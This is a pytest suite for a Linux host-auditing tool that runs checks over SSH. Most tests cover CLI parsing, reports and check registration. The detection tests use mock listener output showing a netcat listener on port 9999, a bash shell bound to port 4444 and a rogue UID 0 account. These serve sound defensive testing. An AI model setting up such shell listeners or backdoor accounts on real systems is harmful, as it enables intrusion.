import json
import tempfile
from pathlib import Path
from unittest.mock import MagicMock, Mock

import pytest

from auditless.checks import (
    CheckResult,
    DetailedSecurityInfo,
    SystemInfo,
    check_active_reverse_shells,
    check_arp_spoofing,
    check_container_escape_indicators,
    check_crypto_miners,
    check_deleted_file_handles,
    check_dns_tampering,
    check_file_integrity_critical_binaries,
    check_hidden_files_in_system_dirs,
    check_kernel_module_integrity,
    check_log_tampering,
    check_privilege_escalation_vectors,
    check_suspicious_network_connections,
    check_weak_password_policy,
    check_world_writable_system_files,
    disable_command_cache,
    gather_rkhunter_scan,
    gather_system_info,
    gather_unused_packages,
    reset_command_cache,
    run_all_checks,
)
from auditless.cli import build_parser, parse_ports
from auditless.report import render_report, render_report_json, render_report_text
from auditless.scanner import COMMON_PORTS, PortStatus


# Disable command caching for tests to ensure fresh mocks
@pytest.fixture(scope="session", autouse=True)
def _disable_cache_for_tests():
    """Disable command cache during testing to prevent stale mock data."""
    disable_command_cache()
    yield
    reset_command_cache()


class TestParsePortsUtil:
    """Tests for port parsing utility"""

    def test_parse_ports_with_none_returns_common_ports(self):
        """Test that None returns default common ports"""
        result = parse_ports(None)
        assert result == COMMON_PORTS

    def test_parse_ports_with_empty_string_returns_common_ports(self):
        """Test that empty string returns default common ports"""
        result = parse_ports("")
        assert result == COMMON_PORTS

    def test_parse_ports_with_single_port(self):
        """Test parsing a single port"""
        result = parse_ports("8080")
        assert result == [8080]

    def test_parse_ports_with_multiple_ports(self):
        """Test parsing multiple comma-separated ports"""
        result = parse_ports("22,80,443")
        assert result == [22, 80, 443]

    def test_parse_ports_with_whitespace(self):
        """Test parsing ports with extra whitespace"""
        result = parse_ports("22, 80, 443")
        assert result == [22, 80, 443]

    def test_parse_ports_with_invalid_port_raises_error(self):
        """Non-integers and ports outside 1..65535 are rejected."""
        from argparse import ArgumentTypeError

        for raw in ("invalid,22", "0", "-1", "65536", "70000", "1.5", "80,nope"):
            with pytest.raises(ArgumentTypeError):
                parse_ports(raw)

    def test_parse_ports_accepts_boundaries(self):
        """The inclusive TCP port bounds parse."""
        assert parse_ports("1") == [1]
        assert parse_ports("65535") == [65535]
        assert parse_ports("1, 65535") == [1, 65535]


class TestRenderReportPorts:
    """Tests for port scan rendering behavior"""

    def _base_system(self):
        return SystemInfo(
            hostname="example",
            kernel="5.15",
            os="Ubuntu",
            uptime="1 day",
            users="1",
        )

    def test_text_report_omits_closed_ports(self):
        system = self._base_system()
        ports = [
            PortStatus(port=22, open=True, reason="Connected"),
            PortStatus(port=80, open=False, reason="timeout"),
        ]

        report = render_report_text(system, [], ports)

        assert "Port    22" in report
        assert "Port    80" not in report
        assert "closed/filtered" not in report

    def test_markdown_report_summarizes_when_no_open_ports(self):
        system = self._base_system()
        ports = [PortStatus(port=25, open=False, reason="timeout")]

        report = render_report(system, [], ports)

        assert "| none | closed/filtered" in report
        assert "| 25 |" not in report

    def test_text_report_shows_summary_when_no_open_ports(self):
        system = self._base_system()
        ports = [PortStatus(port=25, open=False, reason="timeout")]

        report = render_report_text(system, [], ports)

        assert "No open ports found" in report
        assert "Port    25" not in report


class TestBuildParser:
    """Tests for CLI argument parser"""

    def test_parser_branding_auditless_primary(self):
        """Parser presents the canonical auditless entry point."""
        parser = build_parser()
        assert parser.prog == "auditless"
        assert "Auditless" in (parser.description or "")
        assert "auditless" in (parser.epilog or "")

    def test_parser_accepts_hostname_and_username(self):
        """Test parser accepts required hostname and username arguments"""
        parser = build_parser()
        args = parser.parse_args(["localhost", "root", "password"])
        assert args.hostname == "localhost"
        assert args.username == "root"

    def test_parser_has_default_port_22(self):
        """Test parser has default SSH port of 22"""
        parser = build_parser()
        args = parser.parse_args(["localhost", "root", "password"])
        assert args.port == 22

    def test_parser_accepts_custom_port(self):
        """Test parser accepts custom SSH port"""
        parser = build_parser()
        args = parser.parse_args(["localhost", "root", "password", "--port", "2222"])
        assert args.port == 2222

    def test_parser_format_defaults_to_text(self):
        """Test output format defaults to text"""
        parser = build_parser()
        args = parser.parse_args(["localhost", "root", "password"])
        assert args.format == "text"

    def test_parser_accepts_markdown_format(self):
        """Test parser accepts markdown output format"""
        parser = build_parser()
        args = parser.parse_args(["localhost", "root", "password", "--format", "md"])
        assert args.format == "md"

    def test_parser_asks_for_password(self):
        """Test parser recognizes ask-password flag"""
        parser = build_parser()
        args = parser.parse_args(["localhost", "root", "password", "--ask-password"])
        assert args.ask_password is True

    def test_parser_enable_rootkit_scan(self):
        """Test parser recognizes enable-rootkit-scan flag"""
        parser = build_parser()
        args = parser.parse_args(
            ["localhost", "root", "password", "--enable-rootkit-scan"]
        )
        assert args.enable_rootkit_scan is True

    def test_parser_rootkit_scan_defaults_to_false(self):
        """Test that rootkit scan is disabled by default"""
        parser = build_parser()
        args = parser.parse_args(["localhost", "root", "password"])
        assert args.enable_rootkit_scan is False

    def test_parser_check_package_hygiene(self):
        """Test parser recognizes check-package-hygiene flag"""
        parser = build_parser()
        args = parser.parse_args(
            ["localhost", "root", "password", "--check-package-hygiene"]
        )
        assert args.check_package_hygiene is True

    def test_parser_strict_host_key_checking(self):
        """Test parser recognizes strict-host-key-checking flag"""
        parser = build_parser()
        args = parser.parse_args(
            ["localhost", "root", "password", "--strict-host-key-checking"]
        )
        assert args.strict_host_key_checking is True

    def test_parser_strict_host_key_defaults_to_true(self):
        """Strict host key checking is on by default (fail closed)"""
        parser = build_parser()
        args = parser.parse_args(["localhost", "root", "password"])
        assert args.strict_host_key_checking is True

    def test_parser_strict_host_key_opt_out(self):
        """Labs can opt out explicitly with --no-strict-host-key-checking"""
        parser = build_parser()
        args = parser.parse_args(
            ["localhost", "root", "password", "--no-strict-host-key-checking"]
        )
        assert args.strict_host_key_checking is False

    def test_parser_package_hygiene_defaults_to_false(self):
        """Test that package hygiene check is disabled by default"""
        parser = build_parser()
        args = parser.parse_args(["localhost", "root", "password"])
        assert args.check_package_hygiene is False


class TestCheckTestIdRegistry:
    """Every registry check emits its mapped test ID at runtime."""

    def test_registry_covers_run_all_checks(self):
        """All functions invoked by run_all_checks carry an identifier."""
        import inspect
        import re

        import auditless.checks as checks_mod
        from auditless.test_ids import CHECK_TEST_IDS

        called = set(
            re.findall(r"\b(check_\w+)\(", inspect.getsource(checks_mod._check_thunks))
        )
        missing = {
            fn for fn in called if fn.startswith("check_") and fn not in CHECK_TEST_IDS
        }
        assert not missing, f"checks without test IDs: {sorted(missing)}"

    def test_registry_covers_submodule_checks(self):
        """Every check in the satellite modules is registered (no XXXX)."""
        import inspect
        import re

        import auditless.checks_audit as audit_mod
        import auditless.checks_database as database_mod
        import auditless.checks_filesystem as filesystem_mod
        import auditless.checks_packages as packages_mod
        import auditless.checks_tls as tls_mod
        from auditless.test_ids import CHECK_TEST_IDS

        modules = (
            audit_mod,
            filesystem_mod,
            database_mod,
            packages_mod,
            tls_mod,
        )
        for mod in modules:
            names = {
                name
                for name, fn in inspect.getmembers(mod, inspect.isfunction)
                if name.startswith("check_")
            }
            missing = names - set(CHECK_TEST_IDS)
            assert not missing, f"{mod.__name__} unregistered: {sorted(missing)}"
            for name in sorted(names):
                doc = inspect.getdoc(getattr(mod, name)) or ""
                match = re.search(r"Test ID:\s*([A-Z]+-\d+)", doc)
                assert match, f"{name} missing docstring Test ID"
                assert CHECK_TEST_IDS[name] == match.group(1), name

    def test_crash_paths_emit_real_ids(self):
        """Exploding checks fail with registry IDs, never XXXX fallbacks."""
        import re

        from unittest.mock import MagicMock

        from auditless.checks_audit import run_all_audit_checks
        from auditless.checks_database import run_all_database_checks
        from auditless.checks_filesystem import run_all_filesystem_checks
        from auditless.checks_packages import run_all_package_management_checks

        def exploding_ssh() -> MagicMock:
            def boom(command: str, timeout: float = 10.0) -> tuple:  # type: ignore[return]
                raise RuntimeError("transport gone (test)")

            ssh = MagicMock()
            ssh.hostname = "crash-test"
            ssh._client = None
            ssh.run = boom
            return ssh

        runners = (
            run_all_audit_checks,
            run_all_filesystem_checks,
            run_all_database_checks,
            run_all_package_management_checks,
        )
        for run_all in runners:
            results = run_all(exploding_ssh(), "")
            assert results, run_all.__name__
            for result in results:
                assert re.fullmatch(r"[A-Z]+-\d+", result.test_id), (
                    run_all.__name__,
                    result.test_id,
                )

    @pytest.mark.parametrize(
        "func_name,test_id",
        sorted(
            __import__(
                "auditless.test_ids", fromlist=["CHECK_TEST_IDS"]
            ).CHECK_TEST_IDS.items()
        ),
    )
    def test_check_emits_mapped_id(self, func_name, test_id):
        """Each mapped check stamps results with its registry ID."""
        import inspect
        from unittest.mock import MagicMock

        import auditless.checks as checks_mod
        import auditless.checks_audit as audit_mod
        import auditless.checks_container as container_mod
        import auditless.checks_database as database_mod
        import auditless.checks_filesystem as filesystem_mod
        import auditless.checks_packages as packages_mod
        import auditless.checks_tls as tls_mod

        fn = None
        for mod in (
            checks_mod,
            audit_mod,
            filesystem_mod,
            database_mod,
            packages_mod,
            container_mod,
            tls_mod,
        ):
            fn = getattr(mod, func_name, None)
            if fn is not None:
                break
        assert fn is not None, f"{func_name} found in no check module"
        mock_ssh = MagicMock()
        mock_ssh._client = None  # force the ssh.run() path in _run
        mock_ssh.run.return_value = (0, "", "")
        if "password" in inspect.signature(fn).parameters:
            result = fn(mock_ssh, "")
        else:
            result = fn(mock_ssh)
        results = result if isinstance(result, list) else [result]
        assert results, f"{func_name} returned no results"
        for item in results:
            assert (
                item.test_id == test_id
            ), f"{func_name}: {item.test_id!r} != {test_id!r}"


class TestMainScanOrchestration:
    """End-to-end main() flow with a stubbed SSH backend (no network)."""

    def _patch_all(self, monkeypatch, **overrides):
        from auditless import cli
        from auditless.checks import CheckResult, SystemInfo

        info = SystemInfo("h", "TestOS 1.0", "1.0", "1 day", "u")
        check = CheckResult("C", "Item", "pass", "d", "r", test_id="T-1")

        class FakeSession:
            kwargs = None

            def __init__(self, **kwargs):
                FakeSession.kwargs = kwargs

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

        monkeypatch.setattr(cli, "SSHSession", FakeSession)
        monkeypatch.setattr(cli, "gather_system_info", lambda ssh: info)
        monkeypatch.setattr(cli, "run_all_checks", lambda ssh, pw: [check])
        monkeypatch.setattr(
            cli,
            "run_all_checks_parallel",
            lambda ssh, pw, max_workers=8, check_timeout=None: [check],
        )
        for name in (
            "run_all_database_checks",
            "run_all_audit_checks",
            "run_all_filesystem_checks",
            "run_all_package_management_checks",
            "run_all_container_checks",
            "run_all_webserver_checks",
            "run_all_tls_checks",
            "run_all_dns_checks",
        ):
            monkeypatch.setattr(cli, name, lambda *a, **k: [])
        for name in (
            "gather_suid_binaries",
            "gather_root_logins",
            "gather_successful_ssh_logins",
            "gather_failed_ssh_logins",
            "gather_top_processes",
            "gather_disk_usage_dirs",
            "gather_available_updates",
            "gather_firewall_rules",
            "gather_sshd_config_check",
            "gather_failed_systemd_units",
            "gather_sudoers_info",
            "gather_critical_file_permissions",
            "gather_rkhunter_scan",
            "gather_unused_packages",
        ):
            monkeypatch.setattr(cli, name, lambda *a, **k: "x")
        from auditless.scanner import PortStatus as _PortStatus

        monkeypatch.setattr(
            cli,
            "scan_ports",
            lambda host, ports: [
                _PortStatus(port=p, open=True, reason="x") for p in ports
            ],
        )
        return FakeSession

    def test_main_text_scan_prints_report(self, monkeypatch, capsys):
        from auditless import cli

        self._patch_all(monkeypatch)
        assert cli.main(["h", "u", "pw"]) == 0
        assert "h" in capsys.readouterr().out

    def test_profile_fim_threshold_reaches_checks(self, monkeypatch, tmp_path):
        """--profile applies the FIM threshold; the next scan resets it."""
        from auditless import cli
        from auditless.checks import get_fim_max_age_days, set_fim_max_age_days

        self._patch_all(monkeypatch)
        profile = tmp_path / "fim.yaml"
        profile.write_text("name: fim\nfim_max_age_days: 30\n", encoding="utf-8")
        try:
            assert cli.main(["h", "u", "pw", "--profile", str(profile)]) == 0
            assert get_fim_max_age_days() == 30
            assert cli.main(["h", "u", "pw"]) == 0
            assert get_fim_max_age_days() == 90
        finally:
            set_fim_max_age_days(None)

    def test_profile_tls_threshold_reaches_checks(self, monkeypatch, tmp_path):
        """--profile applies the TLS threshold; the next scan resets it."""
        from auditless import cli
        from auditless.checks_tls import (
            get_tls_cert_warn_days,
            set_tls_cert_warn_days,
        )

        self._patch_all(monkeypatch)
        profile = tmp_path / "tls.yaml"
        profile.write_text("name: tls\ntls_cert_warn_days: 45\n", encoding="utf-8")
        try:
            assert cli.main(["h", "u", "pw", "--profile", str(profile)]) == 0
            assert get_tls_cert_warn_days() == 45
            assert cli.main(["h", "u", "pw"]) == 0
            assert get_tls_cert_warn_days() == 30
        finally:
            set_tls_cert_warn_days(None)

    def test_main_jobs_flag_selects_runner(self, monkeypatch):
        """--jobs 1 runs sequential, default/>1 runs the parallel pool."""
        from auditless import cli

        self._patch_all(monkeypatch)
        calls: list[str] = []
        check = CheckResult("C", "Item", "pass", "d", "r", test_id="T-1")
        monkeypatch.setattr(
            cli, "run_all_checks", lambda ssh, pw: calls.append("seq") or [check]
        )
        monkeypatch.setattr(
            cli,
            "run_all_checks_parallel",
            lambda ssh, pw, max_workers=8, check_timeout=None: calls.append("par")
            or [check],
        )
        assert cli.main(["h", "u", "pw", "--jobs", "1"]) == 0
        assert cli.main(["h", "u", "pw"]) == 0
        assert cli.main(["h", "u", "pw", "--jobs", "8"]) == 0
        assert calls == ["seq", "par", "par"]

    def test_main_deadline_partial_report(self, monkeypatch, tmp_path):
        """Expired deadline renders completed phases plus a WARN marker."""
        import json

        from auditless import cli

        self._patch_all(monkeypatch)
        ticks = iter([1000.0, 1000.0, 9999.0])
        monkeypatch.setattr(cli.time, "monotonic", lambda: next(ticks, 9999.0))
        out = tmp_path / "r.json"
        argv = ["h", "u", "pw", "--format", "json", "--output", str(out)]
        assert cli.main(argv + ["--deadline", "60"]) == 0
        report = json.loads(out.read_text(encoding="utf-8"))
        items = [c["item"] for c in report["checks"]]
        assert "Scan deadline exceeded" in items
        assert len(report["checks"]) == 2  # stubbed core check + marker

    def test_main_no_deadline_marker_by_default(self, monkeypatch, tmp_path):
        """Without --deadline the scan completes with no truncation marker."""
        import json

        from auditless import cli

        self._patch_all(monkeypatch)
        out = tmp_path / "r.json"
        argv = ["h", "u", "pw", "--format", "json", "--output", str(out)]
        assert cli.main(argv) == 0
        report = json.loads(out.read_text(encoding="utf-8"))
        assert all(c["item"] != "Scan deadline exceeded" for c in report["checks"])

    def test_main_no_cache_restores_state(self, monkeypatch):
        """--no-cache disables for one scan, then restores prior state."""
        from auditless import cli
        from auditless.checks import (
            disable_command_cache,
            enable_command_cache,
            is_command_cache_enabled,
        )

        self._patch_all(monkeypatch)
        try:
            enable_command_cache()
            assert cli.main(["h", "u", "pw"]) == 0
            assert is_command_cache_enabled() is True
            assert cli.main(["h", "u", "pw", "--no-cache"]) == 0
            assert is_command_cache_enabled() is True
            disable_command_cache()
            assert cli.main(["h", "u", "pw"]) == 0
            assert is_command_cache_enabled() is False
        finally:
            disable_command_cache()

    def test_main_aborts_on_sudo_failure(self, monkeypatch, capsys):
        """Wrong sudo password fails fast with a clear, secret-free error."""
        from auditless import cli

        self._patch_all(monkeypatch)
        monkeypatch.setattr(cli, "_preflight_sudo", lambda ssh, pw: False)
        with pytest.raises(SystemExit) as exc_info:
            cli.main(["h", "u", "pw"])
        assert exc_info.value.code == 2
        err = capsys.readouterr().err
        assert "sudo authentication failed" in err
        assert "--ask-password" in err

    def test_main_proceeds_on_sudo_success(self, monkeypatch):
        """Verified sudo continues into the normal scan."""
        from auditless import cli

        self._patch_all(monkeypatch)
        monkeypatch.setattr(cli, "_preflight_sudo", lambda ssh, pw: True)
        assert cli.main(["h", "u", "pw"]) == 0

    def test_main_skips_preflight_without_password(self, monkeypatch):
        """Key-auth scans never probe sudo (nothing to verify)."""
        from auditless import cli

        self._patch_all(monkeypatch)

        def boom(ssh: object, password: str) -> bool:
            raise AssertionError("preflight must not run without a password")

        monkeypatch.setattr(cli, "_preflight_sudo", boom)
        assert cli.main(["h", "u", "", "--key-file", "/k"]) == 0

    def test_preflight_sudo_paths(self, monkeypatch):
        """Probe truth table: success, failure, and inconclusive sessions."""
        from unittest.mock import MagicMock, Mock

        from auditless import cli

        def session_for(outputs):
            ssh = Mock()
            ssh._client = None
            ssh.run = MagicMock(side_effect=list(outputs))
            return ssh

        assert cli._preflight_sudo(session_for([(0, "", "")]), "pw") is True
        assert cli._preflight_sudo(session_for([(1, "", "")]), "pw") is False
        assert cli._preflight_sudo(session_for([(0, "", "")]), "") is True

        def boom(command, timeout=10.0):
            raise RuntimeError("transport gone")

        odd = Mock()
        odd._client = None
        odd.run = boom
        assert cli._preflight_sudo(odd, "pw") is True

    def test_main_json_scan_writes_file(self, monkeypatch, tmp_path):
        import json

        from auditless import cli

        self._patch_all(monkeypatch)
        out = tmp_path / "r.json"
        assert cli.main(["h", "u", "pw", "--format", "json", "--output", str(out)]) == 0
        assert (
            json.loads(out.read_text(encoding="utf-8"))["summary"]["total_checks"] == 1
        )

    def test_main_markdown_scan_writes_file(self, monkeypatch, tmp_path):
        from auditless import cli

        self._patch_all(monkeypatch)
        out = tmp_path / "r.md"
        assert cli.main(["h", "u", "pw", "--format", "md", "--output", str(out)]) == 0
        assert out.read_text(encoding="utf-8")

    def test_main_passes_key_and_strict_flags(self, monkeypatch):
        from auditless import cli

        fake = self._patch_all(monkeypatch)
        assert (
            cli.main(["h", "u", "", "--key-file", "/k", "--strict-host-key-checking"])
            == 0
        )
        assert fake.kwargs["key_path"] == "/k"
        assert fake.kwargs["strict_host_key_checking"] is True

    def test_main_ssh_failure_exits_2(self, monkeypatch, capsys):
        from auditless import cli

        self._patch_all(monkeypatch)

        class Boom:
            def __init__(self, **kwargs):
                pass

            def __enter__(self):
                raise ConnectionError("nope")

            def __exit__(self, *args):
                return False

        monkeypatch.setattr(cli, "SSHSession", Boom)
        with pytest.raises(SystemExit):
            cli.main(["h", "u", "pw"])
        assert "SSH failed" in capsys.readouterr().err


class TestCheckResult:
    """Tests for CheckResult dataclass"""

    def test_check_result_creation(self):
        """Test creating a CheckResult"""
        result = CheckResult(
            category="Security",
            item="Password Policy",
            status="pass",
            details="Strong password policy enforced",
            recommendation="Keep current settings",
        )
        assert result.category == "Security"
        assert result.status == "pass"
        assert result.item == "Password Policy"

    def test_check_result_with_warning(self):
        """Test CheckResult with warning status"""
        result = CheckResult(
            category="Updates",
            item="System Updates",
            status="warn",
            details="Updates available",
            recommendation="Apply security updates",
        )
        assert result.status == "warn"


class TestSystemInfo:
    """Tests for SystemInfo dataclass"""

    def test_system_info_creation(self):
        """Test creating SystemInfo"""
        info = SystemInfo(
            hostname="ubuntu",
            os="Ubuntu 22.04",
            kernel="5.15.0",
            uptime="30 days",
            users="2 users",
        )
        assert info.hostname == "ubuntu"
        assert info.os == "Ubuntu 22.04"
        assert info.kernel == "5.15.0"


class TestDetailedSecurityInfo:
    """Tests for DetailedSecurityInfo dataclass"""

    def test_security_info_creation(self):
        """Test creating DetailedSecurityInfo"""
        info = DetailedSecurityInfo(
            suid_binaries="5 found",
            root_logins="0",
            successful_ssh_logins="10",
            failed_ssh_logins="2",
            top_processes="systemd, sshd, bash",
            disk_usage_dirs="/var: 80%, /home: 50%",
            available_updates="5 updates available",
            firewall_rules="iptables: 20 rules",
            sshd_config_check="OK",
            failed_systemd_units="0",
            sudoers_info="3 entries",
            critical_file_permissions="OK",
        )
        assert info.suid_binaries == "5 found"
        assert info.firewall_rules == "iptables: 20 rules"

    def test_security_info_with_rootkit_scan(self):
        """Test creating DetailedSecurityInfo with rkhunter results"""
        rkhunter_output = "Rootkit Hunter version 1.4.6\n[OK] No rootkits detected"
        info = DetailedSecurityInfo(
            suid_binaries="5 found",
            root_logins="0",
            successful_ssh_logins="10",
            failed_ssh_logins="2",
            top_processes="systemd, sshd, bash",
            disk_usage_dirs="/var: 80%, /home: 50%",
            available_updates="5 updates available",
            firewall_rules="iptables: 20 rules",
            sshd_config_check="OK",
            failed_systemd_units="0",
            sudoers_info="3 entries",
            critical_file_permissions="OK",
            rootkit_scan=rkhunter_output,
        )
        assert info.rootkit_scan == rkhunter_output
        assert "rootkits" in info.rootkit_scan.lower()

    def test_security_info_with_unused_packages(self):
        """Test creating DetailedSecurityInfo with unused packages info"""
        packages_info = "=== Orphaned/Autoremovable Packages ===\nRemov python3-dev"
        info = DetailedSecurityInfo(
            suid_binaries="5 found",
            root_logins="0",
            successful_ssh_logins="10",
            failed_ssh_logins="2",
            top_processes="systemd, sshd, bash",
            disk_usage_dirs="/var: 80%, /home: 50%",
            available_updates="5 updates available",
            firewall_rules="iptables: 20 rules",
            sshd_config_check="OK",
            failed_systemd_units="0",
            sudoers_info="3 entries",
            critical_file_permissions="OK",
            unused_packages=packages_info,
        )
        assert info.unused_packages == packages_info
        assert "python" in info.unused_packages.lower()


class TestGatherSystemInfo:
    """Tests for gather_system_info function"""

    def test_gather_system_info_with_mock_ssh(self):
        """Test gathering system info with mocked SSH session"""
        # Create mock SSH session
        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "ubuntu\n", ""),  # hostname
                (0, "5.15.0-107\n", ""),  # kernel
                (0, "Ubuntu 22.04.5 LTS\n", ""),  # os
                (0, "up 30 days\n", ""),  # uptime
                (0, "2\n", ""),  # users
            ]
        )

        info = gather_system_info(mock_ssh)
        assert info.hostname == "ubuntu\n"
        assert "Ubuntu" in info.os

    def test_gather_system_info_os_command_sources_release_file(self):
        """OS probe must source /etc/os-release (no dangling else)."""
        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "Ubuntu 22.04.5 LTS", ""))
        gather_system_info(mock_ssh)
        os_cmd = mock_ssh.run.call_args_list[2].args[0]
        assert "/etc/os-release" in os_cmd
        assert "if " in os_cmd and "else" in os_cmd and "fi" in os_cmd


class TestRunAllChecks:
    """Tests for run_all_checks function"""

    def test_run_all_checks_returns_list(self):
        """Test that run_all_checks returns a list of CheckResult objects"""
        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "test output", ""))

        results = run_all_checks(mock_ssh, password="")
        assert isinstance(results, list)
        assert all(isinstance(r, CheckResult) for r in results)

    def test_run_all_checks_has_results(self):
        """Test that run_all_checks returns at least some results"""
        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "test output", ""))

        results = run_all_checks(mock_ssh, password="")
        assert len(results) > 0


class TestGatherRkhunterScan:
    """Tests for gather_rkhunter_scan function"""

    def test_rkhunter_not_installed_returns_none(self):
        """Test that None is returned when rkhunter is not installed"""
        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(1, "not_found", ""))

        result = gather_rkhunter_scan(mock_ssh)
        assert result is None

    def test_rkhunter_installed_and_scan_successful(self):
        """Test successful rkhunter scan"""
        mock_ssh = Mock()
        scan_output = "Rootkit Hunter version 1.4.6\n[OK] No rootkits detected\n[OK] All checks passed"
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "found", ""),  # which rkhunter check
                (0, scan_output, ""),  # actual scan
            ]
        )

        result = gather_rkhunter_scan(mock_ssh)
        assert result is not None
        assert "Rootkit Hunter" in result or "rootkit" in result.lower()

    def test_rkhunter_scan_with_password(self):
        """Test rkhunter scan with sudo password"""
        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "found", ""),  # which rkhunter check
                (0, "[OK] No rootkits detected", ""),  # actual scan with sudo
            ]
        )

        result = gather_rkhunter_scan(mock_ssh, password="test_password")
        assert result is not None
        assert "OK" in result or "rootkit" in result.lower()

    def test_rkhunter_scan_failure_returns_error_message(self):
        """Test rkhunter scan failure handling"""
        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "found", ""),  # which rkhunter check
                (1, "", "rkhunter command failed"),  # scan fails
            ]
        )

        result = gather_rkhunter_scan(mock_ssh)
        assert result == "rkhunter scan failed or produced no output"


class TestCheckAccounts:
    """Tests for UID 0 account enumeration (AUTH-9234)."""

    def test_single_root_passes(self):
        """Only root with UID 0 is clean."""
        from unittest.mock import MagicMock, Mock

        from auditless.checks import check_accounts

        mock_ssh = Mock()
        mock_ssh._client = None
        mock_ssh.run = MagicMock(return_value=(0, "root\n", ""))

        result = check_accounts(mock_ssh)
        assert result.status == "pass"

    def test_multiple_uid_zero_fails(self):
        """Extra UID 0 accounts are a backdoor indicator (fail, not warn)."""
        from unittest.mock import MagicMock, Mock

        from auditless.checks import check_accounts

        mock_ssh = Mock()
        mock_ssh._client = None
        mock_ssh.run = MagicMock(return_value=(0, "root\nevilroot\n", ""))

        result = check_accounts(mock_ssh)
        assert result.status == "fail"
        assert "evilroot" in result.details


class TestCheckStaleUserAccounts:
    """Tests for stale user account detection"""

    def test_stale_user_check_returns_result(self):
        """Test that stale user account check returns a CheckResult"""
        from auditless.checks import check_stale_user_accounts

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "", ""))

        result = check_stale_user_accounts(mock_ssh)
        assert result is not None
        assert hasattr(result, "status")
        assert result.status in ["pass", "warn", "fail"]

    def test_no_stale_users_returns_pass(self):
        """Test when no stale users found"""
        from auditless.checks import check_stale_user_accounts

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "", ""))

        result = check_stale_user_accounts(mock_ssh)
        assert result.status == "pass"


class TestCheckAbnormalNetworkProcesses:
    """Tests for abnormal network process detection"""

    def test_normal_services_returns_pass(self):
        """Test that normal services return PASS"""
        from auditless.checks import check_abnormal_network_processes

        mock_ssh = Mock()
        # Simulate normal listening services (ssh, http, dns)
        output = """LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=1234,fd=3))
LISTEN 0 128 0.0.0.0:80 0.0.0.0:* users:(("nginx",pid=5678,fd=5))
LISTEN 0 128 0.0.0.0:443 0.0.0.0:* users:(("nginx",pid=5678,fd=6))
LISTEN 0 128 127.0.0.1:53 0.0.0.0:* users:(("dnsmasq",pid=9999,fd=10))"""
        mock_ssh.run = MagicMock(return_value=(0, output, ""))

        result = check_abnormal_network_processes(mock_ssh)
        assert result.status == "pass"

    def test_suspicious_netcat_detected(self):
        """Test detection of netcat listener"""
        from auditless.checks import check_abnormal_network_processes

        mock_ssh = Mock()
        output = """LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=1234,fd=3))
LISTEN 0 128 0.0.0.0:9999 0.0.0.0:* users:(("nc",pid=6789,fd=4))"""
        mock_ssh.run = MagicMock(return_value=(0, output, ""))

        result = check_abnormal_network_processes(mock_ssh)
        assert result.status == "warn"
        assert "nc" in result.details.lower() or "netcat" in result.details.lower()

    def test_suspicious_shell_detected(self):
        """Test detection of shell listening"""
        from auditless.checks import check_abnormal_network_processes

        mock_ssh = Mock()
        output = """LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=1234,fd=3))
LISTEN 0 128 0.0.0.0:4444 0.0.0.0:* users:(("bash",pid=7890,fd=5))"""
        mock_ssh.run = MagicMock(return_value=(0, output, ""))

        result = check_abnormal_network_processes(mock_ssh)
        assert result.status == "warn"
        assert (
            "bash" in result.details.lower()
            or "reverse shell" in result.details.lower()
        )

    def test_no_listeners_returns_pass(self):
        """Test when no listeners found"""
        from auditless.checks import check_abnormal_network_processes

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "", ""))

        result = check_abnormal_network_processes(mock_ssh)
        assert result.status == "pass"

    def test_command_failure_returns_pass(self):
        """Test graceful handling of command failure"""
        from auditless.checks import check_abnormal_network_processes

        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(1, "", "Command error"))

        result = check_abnormal_network_processes(mock_ssh)
        assert result.status == "pass"


class TestGatherUnusedPackages:
    """Tests for gather_unused_packages function"""

    def test_unused_packages_apt_system(self):
        """Test package hygiene check on apt-based system"""
        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "apt\n", ""),  # detect package manager
                (0, "Remov python3-pip python3-dev\n", ""),  # autoremovable packages
                (0, "build-essential\ngcc\n", ""),  # dev packages
                (0, "", ""),  # bloat packages
            ]
        )

        result = gather_unused_packages(mock_ssh)
        assert result is not None
        assert (
            "apt" not in result
            or "orphan" in result.lower()
            or "build" in result.lower()
        )

    def test_unused_packages_no_packages(self):
        """Test when no unused packages found"""
        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "apt\n", ""),  # detect package manager
                (0, "", ""),  # no autoremovable
                (0, "", ""),  # no dev packages
                (0, "", ""),  # no bloat
            ]
        )

        result = gather_unused_packages(mock_ssh)
        assert result == "No obvious unused packages detected"

    def test_unused_packages_yum_system(self):
        """Test package hygiene check on yum-based system"""
        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "yum\n", ""),  # detect package manager
                (0, "package-cleanup output\n", ""),  # cleanup output
            ]
        )

        result = gather_unused_packages(mock_ssh)
        assert result is not None

    def test_unused_packages_unknown_manager(self):
        """Test handling of unknown package manager"""
        mock_ssh = Mock()
        mock_ssh.run = MagicMock(return_value=(0, "unknown\n", ""))

        result = gather_unused_packages(mock_ssh)
        assert result == "Package manager not detected (apt/yum not found)"

    def test_unused_packages_with_password(self):
        """Test package hygiene with sudo password"""
        mock_ssh = Mock()
        mock_ssh.run = MagicMock(
            side_effect=[
                (0, "apt\n", ""),  # detect package manager
                (0, "Remov package1\n", ""),  # autoremovable with sudo
                (0, "", ""),  # no dev packages
                (0, "", ""),  # no bloat
            ]
        )

        result = gather_unused_packages(mock_ssh, password="test_pass")
        assert result is not None


class TestCheckSuspiciousProcessLocations:
    """Tests for suspicious process location detection"""

    def test_no_suspicious_processes_returns_pass(self):
        """Test when no processes in suspicious locations"""
